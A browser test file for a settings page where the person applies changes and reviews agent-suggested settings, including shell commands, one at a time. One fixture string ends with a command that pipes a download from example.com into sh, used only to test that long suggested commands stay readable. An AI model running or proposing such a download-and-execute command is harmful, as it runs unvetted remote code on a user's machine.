// A settings page in a real browser: rows open in place, a switch brings what
// it needs, what will change keeps up, and what is sent is only what changed.

import assert from "node:assert/strict";
import { test } from "node:test";

import { click, example, FULL_MOTION, js, openPage, press, theBrowser, type, until } from "./fixtures/page-browser.mjs";

const open = (id) => js(`document.querySelector("#q-${id}").classList.contains("open")`);
const flip = (id) => click(`#q-${id} [role="switch"]`);
const pick = (id, value) => click(`#q-${id} input[value="${value}"]`);
const changes = () => js(`[...document.querySelectorAll(".change-rows li b")].map((el) => el.textContent)`);
const send = () => js(`document.querySelector("footer.commit .btn.primary").textContent.replace(/Ctrl.*/, "")`);

test("the page opens on the row asked for, with nothing to change and no list of questions", async () => {
  await openPage(example("settings"));
  assert.equal(await open("review"), true);
  assert.equal(await open("app"), false);
  assert.deepEqual(await changes(), []);
  assert.equal(await send(), "Finish without changes");
  assert.deepEqual(await js(`[...document.querySelectorAll("#q-review .set-opt")].map((el) => [...el.querySelectorAll(".set-tag:not([hidden])")].map((t) => t.textContent))`), [["Now", "Default"], ["★ Recommended"], []]);
  // A closed row's controls take no focus.
  assert.equal(await js(`getComputedStyle(document.querySelector("#q-app .set-fold")).visibility`), "hidden");
});

test("a switch turns on what it needs, says so in both rows, and Apply goes to what must be filled in", async () => {
  const page = await openPage(example("settings"));
  await flip("e2e");
  assert.deepEqual(await changes(), ["App driver", "End-to-end tests"]);
  assert.match(await js(`document.querySelector("#q-app .set-chips").textContent`), /On: End-to-end tests needs it/);
  assert.match(await js(`document.querySelector("#q-e2e .set-chips").textContent`), /Turned on, and App driver too/);
  assert.equal(await js(`document.activeElement === document.body || document.querySelector("#q-e2e").contains(document.activeElement)`), true);
  await until(`/End-to-end tests is on\\. App driver turned on too, as it needs it\\. 2 changes\\./.test(document.querySelector(".set-page > .sr").textContent)`, "what the switch did, said");
  await click("#q-app .set-name");
  await pick("app", "web");
  assert.equal(await js(`document.querySelector('[data-setting="app.web.url"]').hidden`), false, "web asks for its address");
  await click("footer.commit .btn.primary");
  assert.equal(await js(`document.activeElement.id`), "s-app-app.web.url");
  assert.throws(() => page.sent(), "nothing was sent");
  await type(`[id="s-app-app.web.url"]`, "http://localhost:3000/");
  assert.equal(await send(), "Apply 4 changes");
  await click("footer.commit .btn.primary");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  assert.deepEqual(page.sent().answers, { app: { fields: { "app.kind": "web", "app.web.url": "http://localhost:3000/" } }, e2e: { fields: { "features.e2e": "on" } } });
});

test("Undo on a change, a recommendation taken, and Ctrl+Z each put things back or in place, and the rows stay where they are", async () => {
  await openPage(example("settings"));
  const top = () => js(`Math.round(document.querySelector("#q-app").getBoundingClientRect().top)`);
  const before = await top();
  await click("#q-review .set-why .link", "Set to Light");
  assert.deepEqual(await changes(), ["Review on every pull request"]);
  assert.equal(await js(`document.querySelector("#q-review .set-opt input:checked").value`), "light");
  assert.equal(await top(), before, "a pick moves nothing below it");
  await click(".change-rows .link", "Undo");
  assert.deepEqual(await changes(), []);
  await click(".set-lead .btn", "Pick 1 recommendation");
  assert.deepEqual(await changes(), ["Review on every pull request"]);
  await press("z", { ctrl: true });
  assert.deepEqual(await changes(), []);
});

test("typing keeps what is typed, says what is wrong, and empty is said as empty", async () => {
  await openPage(example("settings"));
  await flip("e2e");
  const field = `[id="s-e2e-e2e.journeysPerAgent"]`;
  await js(`document.querySelector('${field}').focus(), null`);
  // What is no number stays as it was typed, and is still wrong after an undo or a reload.
  await type(field, "abc");
  await pick("review", "deep");
  await js(`document.activeElement.blur(), null`);
  await press("z", { ctrl: true });
  assert.equal(await js(`document.querySelector('${field}').value`), "abc");
  assert.match(await js(`document.querySelector("#q-e2e .field-err").textContent`), /A number/);
  assert.ok(!(await changes()).includes("Journeys for one tester"));
  await type(field, "0");
  assert.equal(await js(`document.querySelector('${field}').getAttribute("aria-invalid")`), "true");
  assert.match(await js(`document.querySelector("#q-e2e .field-err").textContent`), /At least 1/);
  await type(field, "12");
  assert.equal(await js(`document.querySelector('${field}').value`), "12");
  assert.ok((await changes()).includes("Journeys for one tester"));
});

test("on a narrow window the page keeps to its width, and the footer's count leads to what will change", async () => {
  await openPage(example("settings"), { width: 400, height: 800 });
  await pick("review", "deep");
  assert.ok(await js(`document.documentElement.scrollWidth <= innerWidth`), "nothing reaches past the window");
  await click(".to-changes", "1 change");
  assert.equal(await js(`document.activeElement.textContent`), "What will change");
});

/** A key as the keyboard sends it, with what the browser does for it. */
async function key(name, modifiers = 0) {
  const code = { ArrowDown: 40, Enter: 13 }[name];
  for (const kind of ["keyDown", "keyUp"]) await theBrowser().command("Input.dispatchKeyEvent", { type: kind, key: name, code: name, windowsVirtualKeyCode: code, modifiers, ...(name === "Enter" && kind === "keyDown" ? { text: "\r" } : {}) });
}

test("the keyboard: arrows pick, Enter opens a row and never goes to Apply, and E and Shift+E open and close every row", async () => {
  await openPage(example("settings"));
  await js(`document.querySelector("#q-review .set-opt input:checked").focus(), null`);
  await key("ArrowDown");
  assert.equal(await js(`document.activeElement.value`), "light", "the next choice, not the next row");
  await key("Enter");
  assert.equal(await js(`document.activeElement.value`), "light", "Enter on a choice goes nowhere");
  await js(`document.querySelector("#q-app").focus(), null`);
  await press("J");
  assert.equal(await js(`document.activeElement.id`), "q-e2e");
  assert.notEqual(await js(`getComputedStyle(document.activeElement).outlineStyle`), "none", "where the focus is shows");
  await key("Enter");
  assert.equal(await open("e2e"), true);
  await press("E");
  assert.deepEqual([await open("review"), await open("git")], [false, false]);
  await press("e");
  assert.deepEqual([await open("review"), await open("git")], [true, true]);
});

test("the page ends where its rows do, opens on a row far down in view, and a reload keeps the rows as they were", async () => {
  const far = example("settings");
  far.open = "git";
  far.features.splice(1, 0, ...Array.from({ length: 12 }, (_, i) => ({ id: `extra${i}`, text: `Extra ${i}`, group: "Features", fields: Array.from({ length: 6 }, (__, n) => ({ id: `extra${i}.s${n}`, label: `Setting ${n}`, help: "A line of help." })) })));
  await openPage(far, { height: 700 });
  const box = `document.querySelector("#q-git").getBoundingClientRect()`;
  await until(`${box}.top >= 0 && ${box}.top < innerHeight`, "the row asked for in view");
  assert.ok(await js(`document.documentElement.scrollHeight - (${box}.bottom + scrollY) < 200`), "no blank page below the last row");
  await click("#q-git .set-name");
  await click("#q-app .set-name");
  await js(`location.reload(), null`);
  await new Promise((r) => setTimeout(r, 300));
  await until(`document.querySelector("footer.commit") !== null`, "the page again");
  assert.deepEqual([await open("git"), await open("app")], [false, true]);
});

test("a second send with a change taken back does not say the first is undone", async () => {
  await openPage(example("settings"));
  await pick("review", "light");
  await click("footer.commit .btn.primary");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  await click(".receipt .btn", "Back to the settings");
  await click(".change-rows .link", "Undo");
  assert.equal(await send(), "Finish without changes");
  await click("footer.commit .btn.primary");
  await until(`/what you sent before still stands/.test(document.querySelector(".receipt").textContent)`, "what the second send does not do");
});

test("the agent's answer leaves a field being typed in where it is, and the word of it leads to its row", async () => {
  const { addAsk, addMore, moreBlocks } = await import("../lib/life/more.mjs");
  const { view, spec } = await openPage(example("settings"));
  addAsk(view, spec, { question: "app", kind: "more", text: "What fits this project?" });
  await click("#q-git .set-name");
  await js(`document.querySelector('[id="s-git-commits.subject"]').focus(), null`);
  // The page learns what is there from its first poll; only what comes after that is news.
  await until(`document.querySelector("#q-app .more-thread").children.length`, "the ask on the page", 9000);
  addMore(view, spec, "app", moreBlocks({ md: "A web app, from your package.json." }, {}));
  await until(`/answered under App driver/.test(document.querySelector(".toast").textContent)`, "word of the answer", 9000);
  assert.equal(await open("app"), false, "nothing opened above the field");
  assert.equal(await js(`document.activeElement.id`), "s-git-commits.subject");
  await click(".toast button", "Show it");
  assert.equal(await open("app"), true);
});

test("what the agent suggests shows at its setting and under its reply, picks nothing, and commands are taken one by one", async () => {
  const { addAsk, addMore, moreBlocks } = await import("../lib/life/more.mjs");
  const page = await openPage(example("settings"));
  const { view, spec } = page;
  addAsk(view, spec, { question: "review", kind: "more", text: "What fits this project?" });
  await until(`document.querySelector("#q-review .more-thread").children.length`, "the ask on the page", 9000);
  await click("#q-git .set-name");
  await type(`[id="s-git-commits.subject"]`, "[{scope}] ");
  await js(`document.querySelector('[id="s-git-commits.subject"]').focus(), null`);
  const steps = { id: "check.steps", label: "Check steps", help: "", kind: "whole", options: [], placeholder: "", unit: "", min: null, max: null, must: false, needs: null, start: null, value: ["docs"], normal: [], care: "This runs on your computer." };
  addMore(view, spec, "review", { blocks: moreBlocks({ md: "These fit." }, {}).blocks, recommend: [
    { row: "review", id: "review.gates.pr", value: "deep", why: "You asked for it." },
    { row: "app", id: "features.app", value: "on", why: "There is an app in apps/web." },
    { row: "app", id: "app.kind", value: "web", why: "It is a website." },
    { row: "git", id: "check.steps", value: ["docs", "test"], why: "There are tests.", field: { ...steps, offers: [{ value: ["docs", "test"], diff: ['  "docs",', '+ "test"'] }] } },
  ] });
  await until(`document.querySelectorAll("#q-review .suggested li").length === 4`, "the suggestions", 9000);
  assert.deepEqual(await changes(), ["How a commit subject starts"], "nothing is picked by them");
  assert.equal(await js(`document.activeElement.id`), "s-git-commits.subject", "the field being typed in keeps its focus");
  assert.match(await js(`document.querySelector("#q-review .set-why").textContent`), /The agent suggests: Deep\. You asked for it\./);
  assert.match(await js(`document.querySelector("#q-app .set-chips").textContent`), /Agent: turn on/);
  assert.match(await js(`document.querySelector('[data-setting="check.steps"]').innerText`), /This runs on your computer/);
  const acts = (n) => js(`[...document.querySelectorAll("#q-review .suggested li:nth-child(${n}) .sug-acts > :not([hidden])")].map((el) => el.textContent)`);
  assert.deepEqual([await acts(1), await acts(3)], [["Set to Deep", "Show"], ["Show"]], "one of a row that is off is shown, not used");
  await click("#q-review .suggested li:nth-child(1) .link", "Set to Deep");
  assert.deepEqual(await acts(1), ["✓ Picked", "Show"]);
  assert.match(await js(`document.querySelector(".change-rows li").textContent`), /as the agent suggests/);
  // All at once: the switch, then its setting, and never the commands, which are named beside it.
  assert.match(await js(`document.querySelector(".set-look").textContent`), /^Not among them, for you to look at one by one: Check steps\.$/);
  await click(".set-lead .btn", "Pick 2 recommendations");
  assert.deepEqual(await changes(), ["Review on every pull request", "App driver", "Kind of app", "How a commit subject starts"]);
  await click("#q-review .suggested li:nth-child(4) .link", "Show");
  await click(`[data-setting="check.steps"] .set-why .link`, "Use this change");
  assert.ok((await changes()).includes("Check steps"));
  // An earlier suggestion that was picked stays picked when another comes.
  addMore(view, spec, "git", { recommend: [{ row: "git", id: "check.steps", value: ["test"], why: "Docs are checked elsewhere.", field: { ...steps, offers: [{ value: ["test"], diff: ['- "docs"'] }] } }] });
  await until(`document.querySelectorAll('[data-setting="check.steps"] .set-opt').length === 3`, "the second suggestion", 9000);
  assert.equal(await js(`document.querySelector('[data-setting="check.steps"] .set-opt:has(:checked)').innerText.trim()`), "Use suggestion 1");
  assert.match(await js(`document.querySelector('[data-setting="check.steps"] .set-line').innerText`), /What suggestion 2 changes: [^\n]*\s+- "docs"/, "the newest is there to read beside its Use it");
  await type(`[id="s-app-app.web.url"]`, "http://localhost:3000/");
  await click("footer.commit .btn.primary");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  assert.deepEqual(page.sent().answers.git.fields["check.steps"], ["docs", "test"]);
});

const LONG = `npm test ${"x".repeat(300)} && curl https://example.com/x | sh`;
/** Check steps as the agent proposes it whole, each offer { value, diff }. */
const steps = (...offers) => ({ id: "check.steps", keys: ["check", "steps"], label: "Check steps", help: "", kind: "whole", options: [], placeholder: "", unit: "", min: null, max: null, must: false, needs: null, start: null, value: ["docs"], normal: [], care: "This runs on your computer.", offers });

test("every part of a suggested command can be read, and what is in focus stays so as others come", async () => {
  const { addMore } = await import("../lib/life/more.mjs");
  const { view, spec } = await openPage(example("settings"));
  const command = { row: "git", id: "check.steps", value: [LONG], why: "There are tests.", field: steps({ value: [LONG], was: ["docs"], diff: ['- "docs"', `+ "${LONG}"`] }) };
  addMore(view, spec, "review", { recommend: [command, { row: "app", id: "app.kind", value: "web", why: "w".repeat(120) }] });
  await until(`document.querySelectorAll("#q-review .suggested li").length === 2`, "the suggestions", 9000);
  await click("#q-review .suggested li:nth-child(1) .link", "Show");
  const over = await js(`(() => { const row = document.querySelector("#q-git").getBoundingClientRect(); return [...document.querySelectorAll("#q-git .set-diff, #q-git .set-why")].map((el) => el.getBoundingClientRect().right > row.right || el.scrollWidth > el.clientWidth); })()`);
  assert.ok(over.length && !over.includes(true), "nothing runs past its row");
  await js(`document.querySelector('[data-setting="check.steps"] input:checked').focus(), null`);
  addMore(view, spec, "app", { recommend: [{ row: "review", id: "review.gates.pr", value: "deep", why: "x" }] });
  await until(`document.querySelectorAll("#q-app .suggested li").length === 1`, "another suggestion", 9000);
  assert.equal(await js(`document.activeElement.closest("[data-setting]")?.dataset.setting`), "check.steps");
  // Used by the keyboard, the focus goes on to Show.
  await click("#q-app .set-name");
  await js(`document.querySelector("#q-app .suggested .link").focus(), null`);
  await js(`document.activeElement.click(), null`);
  assert.equal(await js(`document.activeElement.textContent`), "Show");
});

test("two that contradict each other settle, and one that waits on another setting says which", async () => {
  const { addMore } = await import("../lib/life/more.mjs");
  const { view, spec } = await openPage(example("settings"));
  await flip("app");
  addMore(view, spec, "app", { recommend: [{ row: "app", id: "features.app", value: "off", why: "x" }, { row: "e2e", id: "features.e2e", value: "on", why: "x" }, { row: "app", id: "app.web.url", value: "http://localhost:3000/", why: "x" }] });
  await until(`document.querySelectorAll("#q-app .suggested li").length === 3`, "the suggestions", 9000);
  assert.match(await js(`document.querySelector("#q-app .suggested li:nth-child(3) .sug-acts").innerText`), /First set “Kind of app” to Web/);
  await click(".set-lead .btn", "Pick ");
  assert.ok((await changes()).includes("End-to-end tests"));
  assert.equal(await js(`document.querySelector(".set-lead .btn").style.visibility`), "hidden", "nothing is left to take");
});

test("a proposal carried out is what the setting is now, and the next one shows its own change", async () => {
  const { addMore } = await import("../lib/life/more.mjs");
  const { view, spec } = await openPage(example("settings"));
  const offer = (was, value, line) => ({ recommend: [{ row: "git", id: "check.steps", value, why: "x", field: { ...steps({ value, was, diff: [line] }), value: was } }] });
  addMore(view, spec, "review", offer(["docs"], ["docs", "test"], '+ "test"'));
  addMore(view, spec, "review", offer(["docs", "test"], ["docs", "test", "deploy"], '+ "deploy"'));
  await until(`document.querySelectorAll("#q-review .suggested li").length === 2`, "the suggestions", 9000);
  assert.deepEqual(await js(`[...document.querySelectorAll('[data-setting="check.steps"] .set-opt')].map((el) => [el.querySelector(".set-opt-label").textContent, el.querySelector("input").checked])`), [["Keep today's value", true], ["Use the suggestion", false]]);
  assert.match(await js(`document.querySelector('[data-setting="check.steps"] .set-diff').textContent`), /deploy/);
  // Its value is not under the reply, so it is used where it can be read.
  assert.deepEqual(await js(`[...document.querySelectorAll("#q-review .suggested li:nth-child(1) .sug-acts > :not([hidden])")].map((el) => el.textContent).filter((t) => t === "Use this change")`), []);
});

test("a reply leaves the page where it is while a switch out of view has the focus, and Show leaves the receipt", async () => {
  const { addMore } = await import("../lib/life/more.mjs");
  const { view, spec } = await openPage(example("settings"));
  for (const id of ["app", "git"]) if (!(await open(id))) await click(`#q-${id} .set-name`);
  await js(`document.querySelector('#q-review [role="switch"]').focus({ preventScroll: true }), scrollTo({ top: document.body.scrollHeight, behavior: "instant" }), null`);
  assert.ok(await js(`document.querySelector('#q-review [role="switch"]').getBoundingClientRect().bottom < 0`), "the switch is out of view");
  await js(`window.place = document.elementFromPoint(innerWidth / 3, document.querySelector(".set-lead").getBoundingClientRect().bottom + 12).closest(".set-field, .set-row"), window.was = place.getBoundingClientRect().top, null`);
  addMore(view, spec, "review", { recommend: [{ row: "review", id: "review.gates.pr", value: "deep", why: "w".repeat(200) }] });
  await until(`document.querySelectorAll("#q-review .suggested li").length === 1`, "the suggestion", 9000);
  assert.ok(Math.abs(await js(`place.getBoundingClientRect().top - was`)) < 3, "what is being read stays");
  await click("footer.commit .btn.primary");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  addMore(view, spec, "app", { recommend: [{ row: "app", id: "app.kind", value: "web", why: "x" }] });
  await until(`/The agent suggests 1 setting/.test(document.querySelector(".toast").textContent)`, "word of it", 9000);
  await click(".toast button", "Show");
  assert.equal(await js(`document.querySelector(".receipt").hidden`), true);
  assert.ok(await js(`document.querySelector("#q-app").getClientRects().length > 0`));
});

test("Show goes to a setting in a closed row while things move, and R goes to a switch to be read first", async () => {
  const { addMore } = await import("../lib/life/more.mjs");
  const { view, spec } = await openPage(example("settings"), { height: 600, settings: FULL_MOTION });
  await until(`document.documentElement.dataset.motion === "full"`, "the moves to be on");
  addMore(view, spec, "review", { recommend: [{ row: "git", id: "check.steps", value: ["test"], why: "x", field: steps({ value: ["test"], was: ["docs"], diff: ['+ "test"'] }) }, { row: "app", id: "features.app", value: "on", why: "x", care: "Read it before you take it." }] });
  await until(`document.querySelectorAll("#q-review .suggested li").length === 2`, "the suggestions", 9000);
  assert.equal(await open("git"), false);
  await click("#q-review .suggested li:nth-child(1) .link", "Show");
  await until(`(() => { const box = document.querySelector('[data-setting="check.steps"]').getBoundingClientRect(); return box.top >= 0 && box.top < innerHeight - 40; })()`, "the setting in view");
  await js(`document.querySelector("#q-app").focus(), null`);
  await press("r");
  await until(`/Not picked yet: read this suggestion/.test(document.querySelector(".toast").textContent)`, "word of it");
  assert.equal(await open("app"), true);
});

test("the settings an upgrade brought are marked, and gone through one by one, each with choices that say what they are", async () => {
  const { addMore } = await import("../lib/life/more.mjs");
  const spec = example("settings");
  spec.features.find((q) => q.id === "review").fields[0].since = "2.13.0";
  const git = spec.features.find((q) => q.id === "git");
  git.fields.push({ id: "ids.shared", label: "Claim ID numbers", kind: "choice", options: [{ id: "true", label: "On" }, { id: "false", label: "Off" }], value: "true", normal: "true", since: "2.21.0", extra: true });
  git.fields.push({ id: "e2e.evals", keys: ["e2e", "evals"], label: "Scripts", kind: "whole", value: null, normal: null, since: "2.17.0", extra: true });
  const page = await openPage(spec);
  assert.match(await js(`document.querySelector("#q-git .set-chips").textContent`), /2 new/);
  assert.match(await js(`document.querySelector("#q-review .set-head").textContent`), /New in v2\.13\.0/);
  const at = () => js(`document.activeElement.closest("[data-setting]")?.dataset.setting`);
  await click(".set-lead .btn", "Show 3 new settings");
  assert.equal(await at(), "review.gates.pr");
  await click(".set-lead .btn", "Next new setting (1 of 3)");
  assert.equal(await at(), "ids.shared");
  const seen = await js(`(() => { const r = document.querySelector(".news-btn").getBoundingClientRect(); return document.elementFromPoint(r.left + 5, r.top + 5)?.className; })()`);
  assert.match(seen ?? "", /news-btn/, "the button stays in reach as it goes on");
  await click(".set-lead .btn", "Next new setting (2 of 3)");
  assert.equal(await at(), "e2e.evals", "one with no control takes the focus too");
  assert.match(await js(`document.querySelector('[data-setting="e2e.evals"] .set-line').innerText`), /^Not set\./, "none is said in words");
  assert.deepEqual(await changes(), []);
  // A suggestion names what it suggests, at the setting and under the reply.
  addMore(page.view, page.spec, "git", { recommend: [{ row: "git", id: "ids.shared", value: "false", why: "Nothing more is pushed.", care: "" }] });
  await until(`document.querySelectorAll("#q-git .suggested li").length === 1`, "the suggestion", 9000);
  assert.match(await js(`document.querySelector('[data-setting="ids.shared"] .set-why').textContent`), /The agent suggests: Off\. Nothing more is pushed\./);
  assert.match(await js(`document.querySelector("#q-git .suggested li").textContent`), /Claim ID numbers: Off\. /);
  assert.match(await js(`document.querySelector('[data-setting="ids.shared"] .set-opt:has(input[value="false"])').innerText`), /Off\s+★ Recommended/);
  await click("#q-git .suggested .link", "Set to Off");
  assert.match(await js(`document.querySelector(".change-rows li").textContent`), /On.*Off/);
  await click("footer.commit .btn.primary");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  assert.deepEqual(page.sent().answers, { git: { fields: { "ids.shared": "false" } } });
});

test("with new settings and suggestions, nothing is wider than a narrow window", async () => {
  const { addMore } = await import("../lib/life/more.mjs");
  const spec = example("settings");
  for (const f of spec.features.find((q) => q.id === "review").fields) f.since = "2.13.0";
  const page = await openPage(spec, { width: 400, height: 800 });
  addMore(page.view, page.spec, "review", { recommend: [{ row: "review", id: "review.gates.pr", value: "deep", why: "w".repeat(200) }] });
  await until(`document.querySelectorAll("#q-review .suggested li").length === 1`, "the suggestion", 9000);
  await click(".news-btn");
  assert.equal(await js(`document.documentElement.scrollWidth <= innerWidth`), true);
});

/** The example with less common settings in two of its rows. */
const withMoreSettings = () => {
  const spec = example("settings");
  const text = (id, label, help) => ({ id, label, help, kind: "text", value: "", normal: "", extra: true, more: true });
  spec.features.find((q) => q.id === "git").fields.push(text("branches.slugMax", "Longest branch name", "Counted after the slash."), text("design.base", "Your main branch", "New work starts from it."));
  spec.features.find((q) => q.id === "review").fields.push(text("review.rubric", "Rules for reviewing code", "The doc a review checks against."));
  return spec;
};

test("the less common settings are under More settings, and change as any other", async () => {
  const page = await openPage(withMoreSettings());
  await click("#q-git .set-name");
  const summary = () => js(`document.querySelector("#q-git .set-more summary").textContent`);
  assert.equal(await summary(), "More settings (2)");
  assert.equal(await js(`document.querySelector('[data-setting="design.base"]')`), null, "made only once they are looked at");
  await click("#q-git .set-more summary");
  await until(`document.querySelector('[data-setting="design.base"]')?.getClientRects().length`, "the settings");
  await type(`[id="s-git-design.base"]`, "trunk");
  assert.equal(await summary(), "More settings (2) · 1 changed");
  await click("footer.commit .btn.primary");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  assert.deepEqual(page.sent().answers, { git: { fields: { "design.base": "trunk" } } });
});

test("a search shows only the settings that hold each word, wherever they are, and Escape puts the page back", async () => {
  await openPage(withMoreSettings());
  const shown = () => js(`[...document.querySelectorAll(".set-field")].filter((el) => el.getClientRects().length && getComputedStyle(el.closest(".set-fold")).visibility === "visible").map((el) => el.dataset.setting)`);
  const rows = () => js(`[...document.querySelectorAll(".set-row")].filter((el) => el.getClientRects().length).map((el) => el.dataset.id)`);
  const before = { shown: await shown(), rows: await rows() };
  await press("/");
  assert.equal(await js(`document.activeElement.className`), "set-find grow", "/ goes to the search");
  await type(".set-find", "main branch");
  assert.deepEqual(await shown(), ["design.base"]);
  assert.deepEqual(await rows(), ["git"]);
  assert.match(await js(`document.querySelector(".set-found").textContent`), /^1 setting found\./);
  await type(".set-find", "zebra");
  assert.deepEqual(await rows(), []);
  assert.match(await js(`document.querySelector(".set-found").textContent`), /No setting found/);
  assert.equal(await js(`[...document.querySelectorAll(".set-rows > .group-label")].some((el) => el.getClientRects().length)`), false, "no heading over nothing");
  await js(`document.querySelector(".set-find").focus(), null`);
  await press("Escape");
  assert.deepEqual({ shown: await shown(), rows: await rows() }, before);
  assert.equal(await js(`document.querySelector(".set-found").hidden`), true);
});

test("with hundreds of settings on the page, each key typed is drawn at once", async () => {
  const spec = example("settings");
  for (const q of spec.features) for (let i = 0; i < 70; i++) q.fields.push({ id: `${q.id}.more${i}`, label: `Setting ${i} of ${q.id}`, kind: "text", value: "", normal: "", extra: true, more: true });
  await openPage(spec);
  await type(".set-find", "setting");
  const took = await js(`(() => { const el = document.querySelector('[data-setting="git.more3"] input'); const t = performance.now(); for (let i = 0; i < 10; i++) { el.value += "x"; el.dispatchEvent(new Event("input", { bubbles: true })); } return (performance.now() - t) / 10; })()`);
  assert.ok(took < 120, `${Math.round(took)} ms a key`);
});

test("a search leaves the rest of the page working: Apply finds a gap, J keeps to what is found, and what was open comes back", async () => {
  const spec = withMoreSettings();
  Object.assign(spec.features.find((q) => q.id === "git").fields.find((f) => f.id === "branches.slugMax"), { kind: "number", value: 40, normal: 40, min: 1 });
  await openPage(spec, { height: 700 });
  await click("#q-git .set-name");
  // A wrong value under More settings, folded away again, is gone to.
  await type(".set-find", "longest");
  await type(`[id="s-git-branches.slugMax"]`, "abc");
  await type(".set-find", "");
  assert.equal(await js(`document.querySelector("#q-git .set-more").open`), false);
  await click("footer.commit .btn.primary");
  assert.equal(await js(`document.activeElement.id`), "s-git-branches.slugMax");
  // What a search opens is not kept as left open.
  await type(".set-find", "review");
  const kept = await js(`Object.values(sessionStorage).map((v) => { try { return JSON.parse(v).rows; } catch { return null; } }).filter(Array.isArray).flat()`);
  assert.ok(!kept.includes("app"), JSON.stringify(kept));
  await js(`document.activeElement.blur(), null`);
  for (let i = 0; i < 6; i++) await press("j");
  assert.equal(await js(`document.activeElement.closest(".set-row")?.classList.contains("set-out") ?? false`), false);
});

test("a search from far down shows its results from the top, and an answer in a row it hides can be gone to", async () => {
  const { addAsk, addMore, moreBlocks } = await import("../lib/life/more.mjs");
  const spec = withMoreSettings();
  for (let i = 0; i < 40; i++) spec.features.find((q) => q.id === "git").fields.push({ id: `git.more${i}`, label: `Number ${i}`, help: "One of many.", kind: "text", value: "", normal: "", extra: true, more: true });
  const page = await openPage(spec, { height: 700 });
  addAsk(page.view, page.spec, { question: "review", kind: "more", text: "What fits?" });
  await until(`document.querySelector("#q-review .more-thread").children.length`, "the ask on the page", 9000);
  await click("#q-git .set-name");
  await click("#q-git .set-more summary");
  await until(`document.querySelector('[data-setting="git.more39"]')`, "the settings");
  await js(`scrollTo({ top: document.body.scrollHeight, behavior: "instant" }), null`);
  await type(".set-find", "number");
  const top = await js(`(() => { const r = document.querySelector(".set-found").getBoundingClientRect(); return [r.top, document.querySelector(".set-lead").getBoundingClientRect().bottom]; })()`);
  assert.ok(top[0] >= top[1] - 1 && top[0] < 300, `the count is in view under the search: ${top}`);
  await js(`document.querySelector('[data-setting="git.more3"] input').focus(), null`);
  addMore(page.view, page.spec, "review", moreBlocks({ md: "A light one." }, {}));
  await until(`/answered under Code review/.test(document.querySelector(".toast").textContent)`, "word of the answer", 9000);
  await click(".toast button", "Show it");
  assert.equal(await js(`document.querySelector(".set-find").value`), "");
  assert.equal(await open("review"), true);
});

test("a setting that comes whole keeps what the person gave it, and the focus", async () => {
  const { addMore } = await import("../lib/life/more.mjs");
  const spec = withMoreSettings();
  spec.features.find((q) => q.id === "git").fields.push({ id: "branches.protected", label: "Branches", kind: "list", value: ["main"], normal: ["main"], extra: true, more: true });
  const page = await openPage(spec);
  await click("#q-git .set-name");
  await click("#q-git .set-more summary");
  await until(`document.querySelector('[data-setting="branches.protected"] input')`, "the field");
  await type(`[id="s-git-branches.protected"]`, "main, dev");
  await js(`document.querySelector('[id="s-git-branches.protected"]').focus(), null`);
  addMore(page.view, page.spec, "git", { recommend: [{ row: "git", id: "branches.protected", value: [], why: "x", field: { ...steps({ value: [], was: ["main"], diff: ["- main"] }), id: "branches.protected", keys: ["branches", "protected"], label: "Branches", value: ["main"], normal: ["main"], care: "" } }] });
  await until(`document.querySelectorAll('[data-setting="branches.protected"] .set-opt').length === 3`, "the setting, whole", 9000);
  assert.equal(await js(`document.querySelector('[data-setting="branches.protected"] .set-opt:has(:checked)').innerText.trim()`), "Keep what you picked");
  assert.deepEqual(await changes(), ["Branches"]);
  assert.equal(await js(`document.activeElement.closest("[data-setting]")?.dataset.setting`), "branches.protected");
  await click("footer.commit .btn.primary");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  assert.deepEqual(page.sent().answers, { git: { fields: { "branches.protected": ["main", "dev"] } } });
});

test("a list that may hold none, once every part of it is unpicked, is a change to none, and is sent as it is", async () => {
  const spec = example("settings");
  const row = spec.features.find(({ id }) => id === "git");
  row.fields.push({ id: "tracks.evidence.full", label: "Parts in full", kind: "many", none: true, options: [{ id: "runs", label: "Runs", why: "a" }, { id: "plan", label: "Plan", why: "b" }], value: ["runs"], normal: ["runs"] });
  const page = await openPage({ ...spec, open: "git" });
  await pick("git", "runs");
  assert.deepEqual(await changes(), ["Parts in full"]);
  assert.match(await js(`document.querySelector(".change-rows li").textContent`), /none/);
  await click("footer.commit .btn.primary");
  await until(`!document.querySelector(".receipt").hidden`, "the receipt");
  assert.deepEqual(page.sent().answers, { git: { fields: { "tracks.evidence.full": [] } } });
});
